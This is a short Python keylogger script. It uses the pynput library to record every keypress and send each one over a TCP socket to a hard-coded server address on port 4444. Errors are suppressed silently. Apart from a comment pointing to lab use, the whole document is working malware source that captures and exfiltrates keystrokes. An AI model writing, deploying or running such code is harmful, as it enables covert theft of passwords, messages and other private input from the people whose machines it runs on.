from pynput.keyboard import Listener
import socket

# Change this to your lab/server IP address
SERVER_IP = '192.168.56.1'  # localhost for testing
PORT = 4444

def send_data(data):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.connect((SERVER_IP, PORT))
            s.sendall(data.encode('utf-8'))
    except Exception as e:
        pass  # Fail silently for stability

def on_press(key):
    try:
        send_data(str(key.char))
    except AttributeError:
        send_data(f"[{key}]")

# Start keylogger
with Listener(on_press=on_press) as listener:
    listener.join()
